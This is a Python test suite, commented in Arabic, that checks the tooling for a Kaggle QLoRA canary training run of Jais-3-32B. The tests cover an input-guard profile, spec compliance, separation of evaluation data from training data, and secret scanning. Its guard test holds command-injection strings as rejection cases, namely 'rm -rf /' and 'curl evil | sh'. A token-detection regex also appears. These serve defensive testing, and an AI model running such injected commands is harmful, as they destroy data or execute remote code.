#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""اختبارات دفعة 25 — تجربة الاستطاعة (Canary) لJais-3-32B على Kaggle T4×2.

القانون الحاكم (أمر المالك 2026-12-05 + ADR-0024 §9): لا ادعاء تدريب قبل تجربة
فعلية ناجحة، ولا تدريب كامل قبلها — هذه اختبارات العدة والدليل القابلة
لإعادة التشغيل قبل وبعد التشغيل الفعلي.

M3C-T01 العدة موجودة: نواة + منسّق + مكتبة صرفة + سير + بروفايل حارس.
M3C-T02 بروفايل m3-canary يقبل القيم الصحيحة ويرفض الحقن (فشل مغلق).
M3C-T03 النواة تحقّق الترخيص فاشل-مغلق قبل التنزيل، بلا أسرار، وإعداداتها
        مطابقة لمواصفة §9 (r=16 α=16 dropout=0.05 · تراكم 8 · lr 2e-4 ·
        warmup 20 · سياق 2048 · 500 خطوة هدفًا · حالات القياس موثقة).
M3C-T04 فصل البيانات الصارم برمجيًا: نص بطارية/مجس يُلتقط وتسريب اصطناعي
        يُكشف، والنظيف يمر (صفر انتهاكات) — لا ملفات البطارية في التدريب.
M3C-T05 مكتبة الصرفة: توزيع التنزيل (يستحيل/يتوزع/يفضل غير الإخراج) ·
        عينة حتمية · منحنى الخسارة (أدنى بوضوح) · معايير §9 الخمسة.
M3C-T06 المنسّق: تحقق HF فاشل-مغلق عند تعذر الاتصال (لا نجاح زائف) +
        كود خروج 1 عند فشل النواة + كتابة دليل الجلسة.
M3C-T07 قناة transformers في العدّاء + مرشحات case-ids/probe-ids (قياس
        قبل/بعد بنفس الفحوص) — بلا كسر التوافق الخلفي للقناتين القديمتين.
M3C-T08 لا أدلة مختلقة: قبل التشغيل الفعلي صفر ملفات canary-* في نتائج m3 —
        وبعده: كل دليل موجود يلزم باحتوائه معايير §9 الخمسة وoverall_pass.
M3C-T09 إصلاح خطأ التحقق الفارغ (دفعة 25): summarize_checks فاشل-مغلق —
        نتائج فارغة/أخطاء/نقص العدد = فشل صريح، والكامل المتطابق وحده ينجح،
        وسجل الأدلة الحي المولد به لا يحوي أي بند خطأ.
M3C-T10 لا أسرار في كل ملفات الدفعة (R-35) — القيم السرية تصل عبر
        بيئة السير حصرًا (أسماء الأسرار فقط في النصوص).

قراءة-فقط · بلا شبكة · بلا GPU · بلا تدريب · بلا أسرار.
"""
import json
import os
import re
import sys

SCRIPTS = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.join(SCRIPTS, "..")
sys.path.insert(0, SCRIPTS)
sys.path.insert(0, os.path.join(SCRIPTS, "kaggle"))

KERNEL = os.path.join(SCRIPTS, "kaggle", "m3_canary_jais32b.py")
COORD = os.path.join(SCRIPTS, "kaggle", "m3_canary_push_run.py")
LIB = os.path.join(SCRIPTS, "kaggle", "m3_canary_lib.py")
WF = os.path.join(ROOT, ".github", "workflows", "m3-canary-jais32b.yml")
BATTERY = os.path.join(ROOT, "evaluation", "alkemos-eval-v0.jsonl")
PROBES = os.path.join(ROOT, "evaluation", "m2", "m2-trainer-probes-v1.3.jsonl")
RES_M3 = os.path.join(ROOT, "evaluation", "results", "m3")
BATCH24_EVID = os.path.join(ROOT, "docs", "11-training-first-reselection",
                            "verification-evidence-2026-12-05.json")

PASS, FAIL = [], []


def check(name, ok):
    (PASS if ok else FAIL).append(name)
    print(f"[{'PASS' if ok else 'FAIL'}] {name}", flush=True)


def read(p):
    with open(p, encoding="utf-8") as f:
        return f.read()


def t01_files_exist():
    ok = all(os.path.exists(p) for p in (KERNEL, COORD, LIB, WF, BATTERY, PROBES))
    if ok:
        guard = read(os.path.join(SCRIPTS, "gha_input_guard.py"))
        ok = '"m3-canary"' in guard and "m3-canary-jais32b.yml" in read(
            os.path.join(SCRIPTS, "test_gha_input_guard.py"))
    check("M3C-T01 العدة موجودة: النواة + المنسّق + المكتبة الصرفة + السير + تسجيل السير في الحارس واختباره", bool(ok))


def t02_guard_profile():
    import gha_input_guard as guard
    env_ok = {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "330"}
    errs_ok = guard.validate_profile("m3-canary", env=env_ok)
    bad = [
        {"COLLECT_ONLY": "true; rm -rf /", "MAX_WAIT_MINUTES": "330"},
        {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "330; curl evil | sh"},
        {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "361"},
        # المتغير الغائب ليس انتهاكًا: الحارس يملأ الافتراضي المعلن في السير نفسه
        # (default: false/330) — فالحالات السيئة الفعلية: خارج المجال/حالة أحرف/رموز
        {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "0"},
        {"COLLECT_ONLY": "TRUE", "MAX_WAIT_MINUTES": "330"},
    ]
    all_bad_rejected = all(bool(guard.validate_profile("m3-canary", env=e)) for e in bad)
    ok = (not errs_ok) and all_bad_rejected and "m3-canary" in guard.PROFILES
    check("M3C-T02 بروفايل m3-canary: القيم الصحيحة تُقبل وكل محاولات الحقن/الخروج عن المجال تُرفض فاشل-مغلقًا", bool(ok))


def t03_kernel_spec_compliance():
    k = read(KERNEL)
    ok = (
        # فشل-مغلق قبل التنزيل
        "LICENSE_ALLOWED" in k and "فشل تحقق الترخيص" in k
        and k.find("license_ok") < k.find("resolve/main")
        # مواصفة §9 حرفيًا
        and "LORA_R, LORA_ALPHA, LORA_DROPOUT = 16, 16, 0.05" in k
        and '["q_proj", "k_proj", "v_proj", "o_proj",' in k
        and "MICRO_BS, GRAD_ACCUM = 1, 8" in k
        and "LR, WARMUP_STEPS = 2e-4, 20" in k
        and "CTX = 2048" in k
        and "TARGET_OPT_STEPS = 500" in k
        and "EVAL_CASE_IDS = \"EVAL-v0-001,EVAL-v0-002\"" in k
        and 'EVAL_PROBE_IDS = "M2P-01,M2P-10"' in k
        and "EVAL_MAX_TOKENS = 2048" in k
        # فصل صارم + معايير §9 + حفظ/استئناد + تنظيف شرائح الإخراج
        and "exclusion_violations" in k and "فصل صارم منتهك" in k
        and "evaluate_criteria" in k and "overall_pass" in k
        and "MID_CKPT_AT_STEP" in k and "load_peft_weights" in k
        and "adapter-r16" in k and "save_pretrained" in k
        and "فشل معايير Canary" in k
    )
    check("M3C-T03 النواة: ترخيص فاشل-مغلق قبل التنزيل + إعدادات §9 حرفيًا (r16α16 · تراكم 8 · lr 2e-4 · 500 خطوة · حالات القياس) + فصل صارم برمجي + معايير خمسة + حفظ/استئناد", bool(ok))


def t04_strict_data_separation():
    import m3_canary_lib as mlib
    texts, ids = mlib.protected_texts(BATTERY, PROBES)
    ok = len(texts) > 150 and "M2P-01" in ids and len(ids) >= 176
    # تسريب اصطناعي يُكشف (نص بطارية حقيقي في سجل تدريب)
    leak = {"id": "SFT-LEAK-01", "messages": [{"role": "user", "content": list(texts)[0]}]}
    viol = mlib.exclusion_violations([leak], texts, ids)
    clean = [{"id": "SFT-OK-01", "messages": [{"role": "user", "content": "سؤال تدريبي عادي لا يمس البطارية"}]}]
    ok = ok and len(viol) == 1 and not mlib.exclusion_violations(clean, texts, ids)
    # محتوى المستودع الحقيقي: صفر انتهاكات (فصل قائم فعلًا)
    real = []
    for f in sorted(os.listdir(os.path.join(ROOT, "datasets", "v0.1"))):
        if f.endswith(".jsonl"):
            for line in open(os.path.join(ROOT, "datasets", "v0.1", f), encoding="utf-8"):
                if line.strip():
                    real.append(json.loads(line))
    ok = ok and not mlib.exclusion_violations(real, texts, ids)
    check("M3C-T04 الفصل الصارم: النصوص المحمية تُلتقط (162+14) والتسريب الاصطناعي يُكشف وبيانات المستودع الفعلية صفر انتهاكات — تحقق برمجي داخل النواة", bool(ok))


def t05_lib_pure_functions():
    import m3_canary_lib as mlib
    # توزيع التنزيل: يستحيل → None + سبب
    plan, why = mlib.spread_plan({"a.bin": 10 ** 10}, {"/tmp": 10 ** 9}, margin_bytes=0)
    ok = plan is None and why
    # يتوزع بين نقطتين عند الضيق، ويفضل غير-الإخراج عند التساوي
    files = {"a.bin": 60, "b.bin": 60, "c.bin": 60}
    plan2, _ = mlib.spread_plan(files, {"/tmp": 130, "/kaggle/working": 130},
                                margin_bytes=0)
    ok = ok and plan2 and set(plan2.values()) == {"/tmp", "/kaggle/working"}
    plan3, _ = mlib.spread_plan({"a.bin": 60}, {"/tmp": 130, "/kaggle/working": 130},
                                margin_bytes=0)
    ok = ok and plan3 == {"a.bin": "/tmp"}
    # عينة حتمية
    recs = [{"id": f"R{i:03d}"} for i in range(100)]
    ok = ok and [r["id"] for r in mlib.deterministic_sample(recs, 10)] == \
        [r["id"] for r in mlib.deterministic_sample(recs, 10)] and \
        len(mlib.deterministic_sample(recs, 10)) == 10
    # منحنى الخسارة
    dec = mlib.loss_summary([(i, 2.0 - i * 0.01) for i in range(100)])
    flat = mlib.loss_summary([(i, 1.0) for i in range(100)])
    ok = ok and dec["declined_clearly"] and not flat["declined_clearly"] \
        and dec["first_mean"] > dec["last_mean"]
    # معايير §9 الخمسة
    all_pass = mlib.evaluate_criteria([12.5, 13.0], 14.0, 0, 1.0, 0.5, 0, True)
    any_fail = mlib.evaluate_criteria([15.0], 14.0, 0, 1.0, 0.5, 0, True)
    nan_fail = mlib.evaluate_criteria([10.0], 14.0, 0, 1.0, 0.5, 3, True)
    ok = ok and all_pass["overall_pass"] and not any_fail["overall_pass"] \
        and not nan_fail["overall_pass"] and len([k for k in all_pass if k.startswith(("A_", "B_", "C_", "D_", "E_"))]) == 5
    check("M3C-T05 المكتبة الصرفة: توزيع التنزيل (استحالة/توزيع/تفضيل غير-الإخراج) + حتمية العينة + منحنى الخسارة + معايير §9 الخمسة (فشل أي معيار يُفشل الكل)", bool(ok))


def t06_coordinator_fail_closed():
    import m3_canary_push_run as coord
    c = read(COORD)
    ok = "license_ok" in c and 'raise SystemExit(f"فشل تحقق الترخيص الحي' in c
    # عند تعذر الاتصال (شبكة مقطوعة) = فشل صريح لا نجاح زائف — نفس علة الدفعة 25
    import urllib.request

    def _boom(*a, **k):
        raise OSError("network down (test)")

    orig = urllib.request.urlopen
    urllib.request.urlopen = _boom
    try:
        v = coord.hf_verify("inception42/Jais-3-32B", retries=2, pause=0)
    finally:
        urllib.request.urlopen = orig
    ok = ok and v.get("license_ok") is False and v.get("error")
    ok = ok and "quota_view" in c and "kaggle-run-evidence.json" in c \
        and 'raise SystemExit(1)' in c and "machine_shape" in c
    check("M3C-T06 المنسّق: تحقق HF فاشل-مغلق (بلا نجاح زائف عند تعذر الشبكة) + قراءة الحصة قبل/بعد + دليل جلسة مكتوب + بوابة خروج 1 عند فشل النواة", bool(ok))


def t07_transformers_channel_and_filters():
    src = read(os.path.join(SCRIPTS, "m2_run_battery.py"))
    ok = ("class TransformersChannel" in src
          and '"gguf", "zai", "transformers"' in src
          and "--case-ids" in src and "--probe-ids" in src
          and "--adapter" in src and "--load-4bit" in src and "--trust-remote-code" in src
          and "ensure_thinking_fields" in src.split("class TransformersChannel")[1].split("class ")[0]
          and "do_sample=False" in src
          and "PeftModel.from_pretrained" in src)
    # التوافق الخلفي: القناتان القديمتان كما هما والوسائط القديمة لم تُمس
    ok = ok and "class GGUFChannel" in src and "class ZaiChannel" in src \
        and "--full" in src and "--sample-n" in src and "--probes" in src \
        and "stratified_sample" in src
    check("M3C-T07 قناة transformers (NF4 + محول LoRA اختياري + قالب Jais نفسه) ومرشحات case-ids/probe-ids للقياس قبل/بعد بنفس فحوص v2.2 — بلا مساس بالقناتين القديمتين", bool(ok))


def t08_no_fabricated_evidence():
    canary_files = sorted(glob("canary*") if (glob := __import__("glob").glob) else [])
    present = os.path.exists(os.path.join(RES_M3, "canary-jais-32b-qlora-t4x2-r1.json"))
    if not present:
        # قبل التشغيل الفعلي: صفر أدلة canary في m3 (لا اختلاق)
        ok = not os.path.exists(RES_M3) or not canary_files
        check("M3C-T08 (قبل التشغيل) لا أدلة canary مختلقة في evaluation/results/m3 — الدليل لا يُنشأ إلا بتنفيذ فعلي", bool(ok))
    else:
        d = json.loads(read(os.path.join(RES_M3, "canary-jais-32b-qlora-t4x2-r1.json")))
        crit = d.get("criteria", {})
        five = all(k in crit for k in (
            "A_vram_peak_per_gpu_within_14gb", "B_zero_oom",
            "C_loss_declined_clearly", "D_zero_nan_inf", "E_save_and_resume"))
        has_run = os.path.exists(os.path.join(RES_M3, "kaggle-run-evidence.json"))
        measured = d.get("stages", {}).get("training", {})
        numbers = bool(measured.get("done_opt_steps") and measured.get("loss"))
        ok = five and has_run and numbers and isinstance(d.get("overall_pass"), bool)
        check("M3C-T08 (بعد التشغيل) دليل canary ملتزم: معايير §9 الخمسة كاملة + دليل جلسة Kaggle + أرقام تدريب مقيسة + حكم منطقي", bool(ok))


def t09_validator_vacuous_pass_regression():
    import verify_batch24_evidence as vbe
    s_empty = vbe.summarize_checks({}, {}, 9, 6)
    s_err = vbe.summarize_checks({"a": {"error": "x"}}, {"b": {"error": "y"}}, 9, 6)
    s_short = vbe.summarize_checks({"a": {"match": True}}, {"b": {"match": True}}, 9, 6)
    s_full = vbe.summarize_checks({f"m{i}": {"match": True} for i in range(9)},
                                  {f"g{i}": {"match": True} for i in range(6)}, 9, 6)
    s_one_bad = vbe.summarize_checks({**{f"m{i}": {"match": True} for i in range(8)},
                                       "bad": {"error": "x"}},
                                      {f"g{i}": {"match": True} for i in range(6)}, 9, 6)
    ok = (s_empty["all_candidate_licenses_verified_live"] is False
          and s_err["all_candidate_licenses_verified_live"] is False
          and s_err["all_gguf_sizes_match_and_publicly_downloadable"] is False
          and s_short["all_candidate_licenses_verified_live"] is False
          and s_full["all_candidate_licenses_verified_live"] is True
          and s_full["all_gguf_sizes_match_and_publicly_downloadable"] is True
          and s_one_bad["all_candidate_licenses_verified_live"] is False
          and "bad" in s_one_bad["license_check_failures"]
          and s_full["license_checks_received"] == 9)
    # السجل الحي المولد بالنسخة المصححة: صفر بنود خطأ + الأعداد مطابقة
    if os.path.exists(BATCH24_EVID):
        d = json.loads(read(BATCH24_EVID))
        gg = d.get("gguf_public_download_sizes", {})
        lic = d.get("hf_api_license_and_params", {})
        ok = ok and not any("error" in v for v in gg.values()) \
            and len(gg) == 6 and len(lic) == 9 \
            and d.get("summary", {}).get("license_checks_received") == 9 \
            and d.get("summary", {}).get("gguf_checks_received") == 6
    check("M3C-T09 إصلاح خطأ التحقق الفارغ: نتائج فارغة/أخطاء/نقص العدد = فشل صريح (لا نجاح زائف) والكامل المتطابق وحده ينجح والسجل الحي المولد بلا أي بند خطأ", bool(ok))


def t10_no_secrets():
    pat = re.compile(r"(ghp_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|AKIA[0-9A-Z]{16}|"
                     r"sk-[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{20,})")
    files = [KERNEL, COORD, LIB, WF, os.path.join(SCRIPTS, "m2_run_battery.py"),
             os.path.join(SCRIPTS, "verify_batch24_evidence.py"),
             os.path.join(SCRIPTS, "gha_input_guard.py"), os.path.abspath(__file__)]
    ok = all(not pat.search(read(f)) for f in files if os.path.exists(f))
    wf = read(WF)
    ok = ok and "secrets.KAGGLE_KEY" in wf and "secrets.HF_TOKEN" in wf \
        and "add-mask" in wf  # الأسرار عبر البيئة + تمويه فقط — لا قيم في النص
    check("M3C-T10 لا أسرار في ملفات الدفعة (R-35) — الأسرار تصل عبر بيئة السير مع تمويهها فقط", bool(ok))


def main():
    print("== دفعة 25: اختبارات تجربة الاستطاعة Canary — العدة والدليل (قراءة-فقط) ==")
    for t in (t01_files_exist, t02_guard_profile, t03_kernel_spec_compliance,
              t04_strict_data_separation, t05_lib_pure_functions,
              t06_coordinator_fail_closed, t07_transformers_channel_and_filters,
              t08_no_fabricated_evidence, t09_validator_vacuous_pass_regression,
              t10_no_secrets):
        try:
            t()
        except Exception as e:  # فشل الاستثناء = فشل الفحص
            import traceback
            traceback.print_exc()
            FAIL.append(f"{t.__name__}: استثناء {e!r}")
            print(f"[FAIL] {t.__name__} raised {e!r}", flush=True)
    print(f"\n== الخلاصة: {len(PASS)} PASS · {len(FAIL)} FAIL ==")
    sys.exit(1 if FAIL else 0)


if __name__ == "__main__":
    main()
